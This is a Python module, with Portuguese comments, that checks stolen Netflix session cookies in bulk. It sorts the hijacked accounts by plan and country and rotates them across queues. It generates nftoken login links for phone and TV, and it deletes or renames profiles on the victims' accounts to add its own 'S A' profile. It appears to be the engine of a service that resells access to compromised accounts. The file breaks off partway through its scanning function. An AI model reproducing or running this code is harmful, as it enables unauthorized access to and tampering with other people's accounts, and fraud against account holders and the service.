# handlers/netflix/engine.py
# ============================================================
# Engine Netflix — SÓ GERAÇÃO DE LINK
# ============================================================
# - Valida cookies (NetflixId + SecureNetflixId)
# - Rotator com 4 filas: 1, 2, 4, 4_br
# - Gera link nftoken (phone + TV)
# - Gerencia perfil "S A" (cria/renomeia/troca idioma)
# - Retorna dict {"success": True/False, ...}
#
# ⚠️ NÃO cobra saldo, NÃO conhece usuário, NÃO grava histórico.
# ============================================================

import os
import re
import json
import time
import shutil
import urllib.parse
import urllib3
import threading
import requests
from pathlib import Path
from datetime import datetime, date
from threading import Lock
from typing import Dict, List, Optional, Tuple

from config import (
    COOKIES_DIR as COOKIE_DIR,
    COOKIES_INVALID_DIR as INVALID_DIR,
    COOKIES_REMOVED_DIR as REMOVED_DIR,
    DATA_DIR,
)

urllib3.disable_warnings()

# ============ ARQUIVOS ============
VALID_COOKIES_1T = DATA_DIR / "valid_cookies_1t.json"
VALID_COOKIES_2T = DATA_DIR / "valid_cookies_2t.json"
VALID_COOKIES_4T = DATA_DIR / "valid_cookies_4t.json"
VALID_COOKIES_4T_BR = DATA_DIR / "valid_cookies_4t_br.json"
INDEX_FILE = DATA_DIR / "rotator_indexes.json"

for d in [COOKIE_DIR, DATA_DIR, INVALID_DIR, REMOVED_DIR]:
    d.mkdir(parents=True, exist_ok=True)

REQUEST_TIMEOUT = 30
MAX_ATTEMPTS_PER_LINK = 15

# ============ PERFIL PADRÃO ============
NOME_PERFIL = "S A"
AVATAR_KEY = "icon1"
IDIOMA_PERFIL = "pt-US"

HASH_ADD_PROFILE    = "cca89a76-1986-49a9-9c8f-afaa2c098ead"
HASH_REMOVE_PROFILE = "be35fe7f-2b59-4169-9c75-474474831d09"
HASH_SAVE_LANGUAGE  = "f56540ec-347c-406f-8685-4d79f5c25055"
HASH_UPDATE_PROFILE = "cfd14150-9a88-4075-8278-e9fb8ce4baa0"

# ============ PLANO → FILA ============
# Mapeia o produto (variação) pra stream do rotator
STREAM_MAP = {
    "basic":        "1",
    "standard":     "2",
    "premium":      "4",
    "premium_br":   "4_br",
    "premium_en":   "4",
    "premium_es":   "4",
}

# ============ API NETFLIX ============
API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
QUERY_PARAMS = {
    "appVersion": "15.48.1", "config": '{"gamesInTrailersEnabled":"false"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US",
    "locale": "en-US", "maxDeviceWidth": "375", "model": "saget", "modelType": "IPHONE8-1",
    "odpAware": "true", "path": '["account","token","default"]', "pathFormat": "graph",
    "pixelDensity": "2.0", "progressive": "false", "responseFormat": "json",
}

BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.client.type": "argo",
    "accept-language": "en-US;q=1",
}

REQUIRED_COOKIE = "NetflixId"


# ============================================================
# UTILITÁRIOS
# ============================================================

def safe_print(text):
    try:
        print(text)
    except UnicodeEncodeError:
        print("[Caractere não suportado]")


def get_primary_language(locale):
    if not locale or locale == 'N/A':
        return None
    return locale.split('-')[0].lower()


def get_country_name(country_code):
    countries = {
        'BR': '🇧🇷 Brasil', 'US': '🇺🇸 Estados Unidos', 'PT': '🇵🇹 Portugal',
        'ES': '🇪🇸 Espanha', 'FR': '🇫🇷 França', 'DE': '🇩🇪 Alemanha',
        'GB': '🇬🇧 Reino Unido', 'CA': '🇨🇦 Canadá', 'MX': '🇲🇽 México',
        'AR': '🇦🇷 Argentina', 'CL': '🇨🇱 Chile', 'CO': '🇨🇴 Colômbia',
        'PE': '🇵🇪 Peru', 'PL': '🇵🇱 Polônia', 'TR': '🇹🇷 Turquia',
        'IN': '🇮🇳 Índia', 'JP': '🇯🇵 Japão', 'KR': '🇰🇷 Coreia',
        'AU': '🇦🇺 Austrália', 'NL': '🇳🇱 Holanda', 'BE': '🇧🇪 Bélgica',
        'CH': '🇨🇭 Suíça', 'SE': '🇸🇪 Suécia', 'NO': '🇳🇴 Noruega',
        'DK': '🇩🇰 Dinamarca', 'FI': '🇫🇮 Finlândia', 'IT': '🇮🇹 Itália',
    }
    return countries.get(country_code, f'🌍 {country_code}')


def get_realistic_headers():
    return {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept-Language': 'pt-BR,pt;q=0.9',
        'Accept': 'text/html',
        'Connection': 'keep-alive',
    }


def extract_netflix_id_from_content(cookie_content):
    if not cookie_content:
        return None
    match = re.search(r'NetflixId=([^;\s\n]+)', cookie_content)
    if match:
        return match.group(1)
    return None


def extract_cookie_dict(text):
    cookie_dict = {}
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            cookie_dict[parts[5]] = parts[6]

    try:
        data = json.loads(text)
    except Exception:
        data = None

    if isinstance(data, list):
        for cookie in data:
            name = cookie.get("name")
            value = cookie.get("value")
            if name in ("NetflixId", "SecureNetflixId") and isinstance(value, str):
                cookie_dict[name] = value
    elif isinstance(data, dict):
        for key in ("NetflixId", "SecureNetflixId"):
            value = data.get(key)
            if isinstance(value, str):
                cookie_dict[key] = value

    for key in ("NetflixId", "SecureNetflixId"):
        if key in cookie_dict:
            continue
        match = re.search(rf"(?<!\w){re.escape(key)}=([^;,\s]+)", text)
        if match:
            cookie_dict[key] = match.group(1)

    return cookie_dict


def extract_all_cookies_from_text(content):
    results = []
    for raw_line in content.splitlines():
        line = raw_line.strip()
        if not line or line.startswith('#'):
            continue
        parts = line.split('\t')
        if len(parts) >= 7 and parts[5] == 'NetflixId':
            netflix_value = parts[6].strip().rstrip('.,;:!?')
            if netflix_value:
                start = max(0, raw_line.find('NetflixId') - 300)
                prefix = content[start:content.find(raw_line)]
                secure_match = re.search(r'SecureNetflixId\s*=\s*([^\s\t\n\r]+)', prefix)
                if secure_match:
                    secure_value = secure_match.group(1).rstrip('.,;:!?')
                    results.append(f"SecureNetflixId={secure_value}\nNetflixId={netflix_value}")
                else:
                    results.append(f"NetflixId={netflix_value}")

    if results:
        seen = set()
        unique = []
        for r in results:
            if r not in seen:
                seen.add(r)
                unique.append(r)
        return unique

    netflix_matches = re.finditer(r'NetflixId\s*=\s*([^\s\t\n\r]+)', content)
    for match in netflix_matches:
        netflix_value = match.group(1).rstrip('.,;:!?')
        start = max(0, match.start() - 300)
        prefix = content[start:match.start()]
        secure_match = re.search(r'SecureNetflixId\s*=\s*([^\s\t\n\r]+)', prefix)
        if secure_match:
            secure_value = secure_match.group(1).rstrip('.,;:!?')
            results.append(f"SecureNetflixId={secure_value}\nNetflixId={netflix_value}")
        else:
            results.append(f"NetflixId={netflix_value}")

    return results


# ============================================================
# GERAÇÃO DE NFToken
# ============================================================

def fetch_nftoken(cookie_dict):
    netflix_id = cookie_dict.get(REQUIRED_COOKIE)
    if not netflix_id:
        raise ValueError("NetflixId nao encontrado")

    headers = dict(BASE_HEADERS)
    cookie_parts = []
    if cookie_dict.get("SecureNetflixId"):
        cookie_parts.append(f"SecureNetflixId={cookie_dict['SecureNetflixId']}")
    cookie_parts.append(f"NetflixId={netflix_id}")
    headers["Cookie"] = "; ".join(cookie_parts)

    response = requests.get(API_URL, params=QUERY_PARAMS, headers=headers,
                            timeout=REQUEST_TIMEOUT, verify=False)
    response.raise_for_status()
    data = response.json()

    token_data = (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
    token = token_data.get("token")
    expires = token_data.get("expires")

    if not token:
        raise ValueError("Token nao encontrado na resposta")

    if isinstance(expires, int) and len(str(expires)) == 13:
        expires //= 1000

    return token, expires


def format_expiry(expires):
    if not isinstance(expires, (int, float)):
        return "Desconhecido"
    try:
        return datetime.fromtimestamp(expires).strftime("%d/%m/%Y %H:%M:%S")
    except Exception:
        return str(expires)


def generate_nftoken_link(cookie_content):
    """Retorna ({link, expires, token}, None) ou (None, "erro")."""
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return None, "Cookie inválido"

        token, expires = fetch_nftoken(cookie_dict)
        link = f"https://netflix.com/unsupported?nftoken={token}"
        expiry_str = format_expiry(expires)

        return {
            "link": link,
            "expires": expiry_str,
            "token": token,
        }, None
    except Exception as e:
        return None, str(e)


def convert_to_tv_link(original_link):
    """Converte link phone → link TV."""
    match = re.search(r'nftoken=([^&\s]+)', original_link)
    if match:
        return f"https://netflix.com/tv2?nftoken={match.group(1)}"
    return original_link


# ============================================================
# INFO DA CONTA
# ============================================================

def extract_account_info_from_text(response_text):
    result = {
        'plan': 'Desconhecido', 'max_streams': '?', 'first_name': 'N/A',
        'country': 'N/A', 'country_code': '', 'membership_status': 'UNKNOWN',
        'is_active': False, 'locale_primary': None, 'is_on_hold': False,
        'has_service': True, 'cancel_date': None, 'service_end_reason': None,
        'plan_type': 'other',
    }
    if not response_text:
        return result

    status_match = re.search(r'"membershipStatus"\s*:\s*"([^"]+)"', response_text)
    if status_match:
        result['membership_status'] = status_match.group(1)
        result['is_active'] = (result['membership_status'] == 'CURRENT_MEMBER')
    else:
        if 'CURRENT_MEMBER' in response_text:
            result['membership_status'] = 'CURRENT_MEMBER'
            result['is_active'] = True

    match = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', response_text)
    if match:
        result['country_code'] = match.group(1)
        result['country'] = get_country_name(result['country_code'])

    match = re.search(r'"firstName"\s*:\s*"([^"]+)"', response_text)
    if match:
        first_name = match.group(1)
        try:
            first_name = first_name.encode('latin1').decode('unicode_escape')
        except Exception:
            pass
        result['first_name'] = first_name

    match = re.search(r'"maxStreams"\s*:\s*(\d+)', response_text)
    if match:
        max_streams = match.group(1)
        result['max_streams'] = max_streams
        locale_match = re.search(
            r'"userLocale"\s*:\s*\{[^}]*"locale"\s*:\s*\{[^}]*"id"\s*:\s*"([^"]+)"',
            response_text
        )
        if locale_match:
            result['locale_primary'] = get_primary_language(locale_match.group(1))

        plan_type = get_plan_type_by_streams(
            max_streams, result['locale_primary'] or '', result['country_code']
        )
        result['plan_type'] = plan_type
        result['plan'] = get_plan_display_by_type(plan_type)

    hold_match = re.search(
        r'"growthHoldMetadata"\s*:\s*\{[^}]*"isUserOnHold"\s*:\s*(true|false)',
        response_text, re.DOTALL
    )
    if hold_match:
        result['is_on_hold'] = hold_match.group(1) == 'true'

    has_service_match = re.search(r'"hasService"\s*:\s*(true|false)', response_text)
    if has_service_match:
        result['has_service'] = has_service_match.group(1) == 'true'

    cancel_match = re.search(r'"cancelDate"\s*:\s*"([^"]+)"', response_text)
    if cancel_match:
        result['cancel_date'] = cancel_match.group(1)

    if result['is_on_hold'] or not result['has_service']:
        result['is_active'] = False

    return result


def get_plan_type_by_streams(max_streams, locale_primary='', country_code=''):
    if max_streams == '1':
        return 'basic'
    elif max_streams == '2':
        return 'standard'
    elif max_streams == '4':
        if locale_primary == 'pt':
            return 'premium_br'
        elif locale_primary == 'en':
            return 'premium_en'
        elif locale_primary == 'es':
            return 'premium_es'
        else:
            return 'premium'
    return 'other'


def get_plan_display_by_type(plan_type):
    displays = {
        'basic': '🟦 Basic (1 tela)', 'standard': '🟪 Standard (2 telas)',
        'premium': '🟥 Premium (4 telas)', 'premium_br': '🇧🇷 Premium PT (4 telas)',
        'premium_en': '🇺🇸 Premium EN (4 telas)', 'premium_es': '🇪🇸 Premium ES (4 telas)',
        'other': 'Outro',
    }
    return displays.get(plan_type, 'Desconhecido')


# ============================================================
# VALIDAÇÃO DE COOKIE
# ============================================================

def check_cookie_validity_simple(cookie_content):
    """Retorna (valid, error, account_info)."""
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return False, "Cookie inválido", None

        netflix_id = cookie_dict.get(REQUIRED_COOKIE)
        if not netflix_id:
            return False, "NetflixId não encontrado", None

        session = requests.Session()
        session.headers.update(get_realistic_headers())
        for name, value in cookie_dict.items():
            session.cookies.set(name, value)

        response = session.get('https://www.netflix.com/account',
                               timeout=REQUEST_TIMEOUT, allow_redirects=True)

        if response.status_code != 200:
            return False, f"HTTP {response.status_code}", None

        account_info = extract_account_info_from_text(response.text)

        if 'payment' in response.url or 'updatepayment' in response.url:
            return False, "Conta com pagamento pendente", account_info

        if account_info.get('is_on_hold'):
            return False, "Conta em HOLD", account_info

        if not account_info.get('has_service', True):
            return False, "Serviço inativo", account_info

        if not account_info.get('is_active', False):
            return False, f"Conta {account_info.get('membership_status', 'INATIVA')}", account_info

        result, gen_error = generate_nftoken_link(cookie_content)
        if not result:
            return False, f"Falha ao gerar link: {gen_error}", account_info

        return True, "OK", account_info
    except requests.exceptions.Timeout:
        return False, "Timeout", None
    except Exception as e:
        return False, str(e), None


def get_cookie_account_info(cookie_content):
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return None

        session = requests.Session()
        session.headers.update(get_realistic_headers())
        for name, value in cookie_dict.items():
            session.cookies.set(name, value)

        response = session.get('https://www.netflix.com/account',
                               timeout=REQUEST_TIMEOUT, allow_redirects=True)
        return extract_account_info_from_text(response.text)
    except Exception:
        return None


# ============================================================
# RECUPERAR SecureNetflixId
# ============================================================

def _recuperar_cookie_completo(cookies):
    netflix_id = cookies.get("NetflixId")
    if not netflix_id:
        return None

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Accept": "text/html",
        "Cookie": f"NetflixId={netflix_id}",
    }
    try:
        r = requests.get("https://www.netflix.com/account",
                         headers=headers, timeout=REQUEST_TIMEOUT,
                         allow_redirects=True, verify=False)

        cookies_novos = {}
        for sc in r.raw.headers.getlist("Set-Cookie"):
            m = re.match(r"^([^=]+)=([^;]+)", sc)
            if m:
                cookies_novos[m.group(1).strip()] = m.group(2).strip()

        if "SecureNetflixId" not in cookies_novos:
            return None

        cookie_final = {
            "NetflixId": cookies_novos.get("NetflixId", netflix_id),
            "SecureNetflixId": cookies_novos["SecureNetflixId"],
        }
        return cookie_final
    except Exception:
        return None


# ============================================================
# PERFIL
# ============================================================

def _perfil_ck(cookies):
    return {k: v for k, v in cookies.items()
            if k in ("NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent")}


def _perfil_hdr(op, referer=None):
    return {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Accept": "*/*",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
        "Content-Type": "application/json",
        "Origin": "https://www.netflix.com",
        "Referer": referer or "https://www.netflix.com/account/profiles",
        "X-Netflix.Context.App-Version": "v7c4a1e68",
        "X-Netflix.Context.Form-Factor": "phone",
        "X-Netflix.Context.Locales": "pt-BR",
        "X-Netflix.Context.Operation-Name": op,
        "X-Netflix.Request.Attempt": "1",
    }


def _perfil_listar_guids(cookies):
    h = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Accept": "text/html",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
    }
    try:
        r = requests.get("https://www.netflix.com/account/profiles",
                         headers=h, cookies=_perfil_ck(cookies),
                         timeout=REQUEST_TIMEOUT, verify=False)
    except Exception:
        return []

    if r.status_code != 200:
        return []

    m = re.search(
        r'"showPrivacyAndDataSettings"\s*:\s*\{[^}]*"value"\s*:\s*\[([^\]]+)\]',
        r.text
    )
    if not m:
        return []

    return re.findall(r'"([A-Z0-9]{26})"', m.group(1))


def _perfil_add(cookies, nome=NOME_PERFIL, avatar=AVATAR_KEY):
    payload = {
        "operationName": "AddProfile",
        "extensions": {"persistedQuery": {"id": HASH_ADD_PROFILE, "version": 102}},
        "variables": {"name": nome, "avatarKey": avatar, "isKids": False},
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("AddProfile"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"

    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"

    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]

    if isinstance(data, dict) and data.get("errors"):
        return False, data["errors"]

    inner = data.get("data") if isinstance(data, dict) else None
    if not isinstance(inner, dict):
        return False, f"data inválido"

    profile_data = inner.get("addProfile")
    if not isinstance(profile_data, dict):
        return False, f"addProfile inválido"

    if profile_data.get("errors"):
        return False, profile_data["errors"]

    return True, data


def _perfil_rename(cookies, guid, novo_nome, gender="UNSPECIFIED"):
    payload = {
        "operationName": "updateProfileInfo",
        "extensions": {"persistedQuery": {"id": HASH_UPDATE_PROFILE, "version": 102}},
        "variables": {"id": guid, "name": novo_nome, "gender": gender},
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("updateProfileInfo",
                                              referer=f"https://www.netflix.com/settings/profile/{guid}"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"

    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"

    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]

    if isinstance(data, dict) and data.get("errors"):
        return False, data["errors"]

    return True, data


def _perfil_set_lang(cookies, guid, primary=IDIOMA_PERFIL, secondary=None):
    if secondary is None:
        secondary = ["en-US"]

    payload = {
        "operationName": "LanguageSettingsTemplateSaveLanguages",
        "extensions": {"persistedQuery": {"id": HASH_SAVE_LANGUAGE, "version": 102}},
        "variables": {
            "primaryLanguage": primary,
            "secondaryLanguages": secondary,
            "profileGuid": guid,
        },
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("LanguageSettingsTemplateSaveLanguages",
                                              referer=f"https://www.netflix.com/settings/language/{guid}"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"

    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"

    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]

    if isinstance(data, dict) and data.get("errors"):
        return False, data["errors"]

    return True, data


def criar_ou_atualizar_perfil(cookies):
    """
    Fluxo:
      0. Recupera SecureNetflixId
      1. Lista perfis
      2. Se >= 5: exclui 5º → se falhar, exclui 4º
      3. Tenta CRIAR "S A" → se falha, RENOMEIA último → se falha, só muda idioma
    """

    # PASSO 0
    if "SecureNetflixId" not in cookies:
        safe_print(f"🔑 Recuperando SecureNetflixId...")
        cookies_completos = _recuperar_cookie_completo(cookies)
        if cookies_completos:
            cookies = cookies_completos

    # PASSO 1
    guids = _perfil_listar_guids(cookies)
    if not guids:
        return False, "Nenhum perfil encontrado"

    guids_antes = list(guids)
    total_antes = len(guids_antes)
    ultimo = guids_antes[-1]
    quarto = guids_antes[-2] if total_antes >= 2 else ultimo

    # PASSO 2
    if total_antes >= 5:
        ok_rm5, _ = _perfil_remove(cookies, ultimo)
        if ok_rm5:
            guids_antes.remove(ultimo)
            time.sleep(2)
        else:
            ok_rm4, _ = _perfil_remove(cookies, quarto)
            if ok_rm4:
                guids_antes.remove(quarto)
                time.sleep(2)

    # PASSO 3
    ok_add, data_add = _perfil_add(cookies, NOME_PERFIL)
    if ok_add:
        time.sleep(1.5)
        novos = _perfil_listar_guids(cookies)
        novo_guid = next((g for g in novos if g not in set(guids_antes)), None)
        if not novo_guid:
            novo_guid = novos[-1] if novos else None

        if novo_guid:
            ok_lang, _ = _perfil_set_lang(cookies, novo_guid, IDIOMA_PERFIL)
            return True, {
                "acao": "criado",
                "guid": novo_guid,
                "nome": NOME_PERFIL,
                "idioma_ok": ok_lang,
            }

        return True, {"acao": "criado", "guid": None, "nome": NOME_PERFIL, "idioma_ok": False}

    # PASSO 4 — RENOMEAR
    alvo = guids_antes[-1] if guids_antes else ultimo
    ok_re, _ = _perfil_rename(cookies, alvo, NOME_PERFIL)

    if ok_re:
        ok_lang, _ = _perfil_set_lang(cookies, alvo, IDIOMA_PERFIL)
        return True, {
            "acao": "renomeado",
            "guid": alvo,
            "nome": NOME_PERFIL,
            "idioma_ok": ok_lang,
        }

    # PASSO 5 — SÓ IDIOMA
    ok_lang, _ = _perfil_set_lang(cookies, alvo, IDIOMA_PERFIL)
    if ok_lang:
        return True, {
            "acao": "idioma_atualizado_ultimo",
            "guid": alvo,
            "nome": "desconhecido",
            "idioma_ok": True,
        }

    return False, "Todos os métodos falharam"


def _perfil_remove(cookies, guid):
    payload = {
        "operationName": "RemoveProfile",
        "extensions": {"persistedQuery": {"id": HASH_REMOVE_PROFILE, "version": 102}},
        "variables": {"id": guid},
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("RemoveProfile"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"

    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"

    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]

    if isinstance(data, dict) and data.get("errors"):
        return False, data["errors"]

    return True, data


# ============================================================
# ROTATOR
# ============================================================

def load_rotator_indexes():
    try:
        if INDEX_FILE.exists():
            with open(INDEX_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
                return data.get('indexes', {})
    except Exception:
        pass
    return {}


def save_rotator_indexes(indexes):
    try:
        with open(INDEX_FILE, 'w', encoding='utf-8') as f:
            json.dump({'indexes': indexes, 'last_update': datetime.now().isoformat()},
                      f, indent=2, ensure_ascii=False)
    except Exception as e:
        safe_print(f"Erro ao salvar índices: {e}")


class CookieRotator:
    def __init__(self):
        self.lock = Lock()
        self.current_indexes = load_rotator_indexes()
        for stream in ['1', '2', '4', '4_br']:
            if stream not in self.current_indexes:
                self.current_indexes[stream] = 0
        self.cookies_cache = {'1': [], '2': [], '4': [], '4_br': []}
        self.stats = {
            '1': {'valid': 0, 'used': 0}, '2': {'valid': 0, 'used': 0},
            '4': {'valid': 0, 'used': 0}, '4_br': {'valid': 0, 'used': 0},
        }
        self.load_all_cookies()

    def _get_json_file(self, stream):
        return {
            '1': VALID_COOKIES_1T, '2': VALID_COOKIES_2T,
            '4': VALID_COOKIES_4T, '4_br': VALID_COOKIES_4T_BR,
        }.get(stream)

    def load_cookies_from_file(self, json_file, stream_type):
        try:
            if json_file and json_file.exists():
                with open(json_file, 'r', encoding='utf-8', errors='ignore') as f:
                    data = json.load(f)
                    cookies = data.get('cookies', [])
                    self.cookies_cache[stream_type] = cookies
                    self.stats[stream_type]['valid'] = len(cookies)
                    safe_print(f"📊 Netflix {stream_type} tela: {len(cookies)} contas")
        except Exception as e:
            safe_print(f"Erro ao carregar Netflix {stream_type}: {e}")

    def load_all_cookies(self):
        self.load_cookies_from_file(VALID_COOKIES_1T, '1')
        self.load_cookies_from_file(VALID_COOKIES_2T, '2')
        self.load_cookies_from_file(VALID_COOKIES_4T, '4')
        self.load_cookies_from_file(VALID_COOKIES_4T_BR, '4_br')

    def save_cookies_to_file(self, stream_type):
        json_file = self._get_json_file(stream_type)
        if not json_file:
            return
        try:
            cookies = self.cookies_cache[stream_type]
            data_to_save = []
            for c in cookies:
                c_copy = c.copy()
                c_copy.pop('content', None)
                c_copy.pop('last_link', None)
                data_to_save.append(c_copy)
            with open(json_file, 'w', encoding='utf-8', errors='ignore') as f:
                json.dump({'cookies': data_to_save, 'last_update': datetime.now().isoformat()},
                          f, indent=2, ensure_ascii=False)
        except Exception as e:
            safe_print(f"Erro ao salvar Netflix {stream_type}: {e}")

    def save_indexes(self):
        save_rotator_indexes(self.current_indexes)

    def add_valid_cookie(self, cookie_file, cookie_content, link_info, account_info=None):
        with self.lock:
            netflix_id = extract_netflix_id_from_content(cookie_content)
            if netflix_id:
                for stream in ['1', '2', '4', '4_br']:
                    for existing in self.cookies_cache[stream]:
                        if existing.get('netflix_id') == netflix_id:
                            return

            max_streams = account_info.get('max_streams', '?') if account_info else '?'
            locale_primary = account_info.get('locale_primary', '') if account_info else ''

            if max_streams == '4':
                stream_type = '4_br' if locale_primary == 'pt' else '4'
            elif max_streams in ['1', '2']:
                stream_type = str(max_streams)
            else:
                return

            cookie_data = {
                'file': str(cookie_file),
                'name': cookie_file.name,
                'netflix_id': netflix_id,
                'first_seen': datetime.now().isoformat(),
                'times_used': 0,
                'last_used': None,
                'plan': account_info.get('plan', 'Desconhecido') if account_info else 'Desconhecido',
                'plan_type': account_info.get('plan_type', 'other') if account_info else 'other',
                'max_streams': max_streams,
                'first_name': account_info.get('first_name', 'N/A') if account_info else 'N/A',
                'country': account_info.get('country', 'N/A') if account_info else 'N/A',
                'country_code': account_info.get('country_code', '') if account_info else '',
                'locale_primary': locale_primary,
            }

            existing = next((c for c in self.cookies_cache[stream_type] if c['name'] == cookie_file.name), None)
            if existing:
                existing.update(cookie_data)
            else:
                self.cookies_cache[stream_type].append(cookie_data)
                self.stats[stream_type]['valid'] += 1

            self.save_cookies_to_file(stream_type)

    def get_next_cookie_by_stream(self, stream_type):
        with self.lock:
            stream = str(stream_type)
            if stream not in ['1', '2', '4', '4_br']:
                return None

            cookies = self.cookies_cache.get(stream, [])
            if not cookies:
                return None

            valid_cookies = [c for c in cookies if Path(c['file']).exists()]
            if len(valid_cookies) != len(cookies):
                self.cookies_cache[stream] = valid_cookies
                self.stats[stream]['valid'] = len(valid_cookies)
                self.save_cookies_to_file(stream)
                cookies = valid_cookies

            if not cookies:
                return None

            idx = self.current_indexes.get(stream, 0)
            if idx >= len(cookies):
                idx = 0
                self.current_indexes[stream] = 0
                self.save_indexes()

            chosen = cookies[idx]
            self.current_indexes[stream] = (idx + 1) % len(cookies)
            self.save_indexes()
            chosen['times_used'] = chosen.get('times_used', 0) + 1
            self.stats[stream]['used'] += 1
            self.save_cookies_to_file(stream)
            return chosen

    def remove_cookie(self, cookie_name):
        with self.lock:
            for stream in ['1', '2', '4', '4_br']:
                removed = False
                self.cookies_cache[stream] = [c for c in self.cookies_cache[stream] if c['name'] != cookie_name]
                if len(self.cookies_cache[stream]) != self.stats[stream]['valid']:
                    self.stats[stream]['valid'] = len(self.cookies_cache[stream])
                    removed = True
                if removed:
                    self.save_cookies_to_file(stream)

    def get_cookie_by_name(self, name):
        for stream in ['1', '2', '4', '4_br']:
            for c in self.cookies_cache.get(stream, []):
                if c['name'] == name:
                    return c
        return None

    def get_stats(self):
        total = sum(self.stats[t]['valid'] for t in ['1', '2', '4', '4_br'])
        return {
            'total_valid': total,
            'by_stream': {
                '1': self.stats['1']['valid'],
                '2': self.stats['2']['valid'],
                '4': self.stats['4']['valid'],
                '4_br': self.stats['4_br']['valid'],
            },
            'used': {
                '1': self.stats['1']['used'],
                '2': self.stats['2']['used'],
                '4': self.stats['4']['used'],
                '4_br': self.stats['4_br']['used'],
            },
        }


# ============================================================
# INSTÂNCIA
# ============================================================

try:
    cookie_rotator = CookieRotator()
    safe_print("✅ Netflix CookieRotator inicializado!")
except Exception as e:
    safe_print(f"❌ Erro ao inicializar Netflix CookieRotator: {e}")
    cookie_rotator = None


# ============================================================
# ARQUIVOS
# ============================================================

def get_cookie_files():
    if not COOKIE_DIR.exists():
        return []
    return [f for f in COOKIE_DIR.iterdir() if f.is_file() and f.name.endswith('.txt')]


def read_cookie_file(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            if not content.strip():
                return None, "Arquivo vazio"
            cookie_dict = extract_cookie_dict(content)
            if cookie_dict.get("NetflixId"):
                return content, None
            return None, "NetflixId não encontrado"
    except Exception as e:
        return None, str(e)


def remove_invalid_cookie(cookie_file, reason):
    try:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_reason = re.sub(r'[^a-zA-Z0-9]', '_', reason)[:30]
        new_name = f"{timestamp}_{safe_reason}_{cookie_file.name}"
        destino = REMOVED_DIR / new_name
        shutil.move(str(cookie_file), str(destino))
        if cookie_rotator:
            cookie_rotator.remove_cookie(cookie_file.name)
        return True
    except Exception:
        try:
            cookie_file.unlink()
        except Exception:
            pass
        return False


# ============================================================
# SCAN
# ============================================================

def scan_and_update_valid_cookies():
    safe_print("🔍 Scan Netflix iniciado...")
    cookie_files = get_cookie_files()
    safe_print(f"📁 Encontrados {len(cookie_files)} arquivos")

    stats = {'valid': 0, 'invalid': 0, 'hold': 0, 'canceled': 0, 'payment_error': 0}
    seen_netflix_ids = set()

    for cookie_file in cookie_files:
        if not cookie_rotator:
            break

        existing = cookie_rotator.get_cookie_by_name(cookie_file.name)
        if existing:
            continue

        content, error = read_cookie_file(cookie_file)
        if error:
            remove_invalid_cookie(cookie_file, error)
            stats['invalid'] += 1
            continue

        netflix_id = extract_netflix_id_from_content(content)
        if netflix_id in seen_netflix_ids:
            remove_invalid_cookie(cookie_file, "Duplicado")
            stats['invalid'] += 1
            continue

        is_valid, err, acc_info = check_cookie_validity_simple(content)
        if not is_valid:
            if "HOLD" in err:
                stats['hold'] += 1
            elif "cancelada" in err.lower():
                stats['canceled'] += 1
            elif "pagamento" in err.lower():
                stats['payment_error'] += 1
            else:
                stats['invalid'] += 1
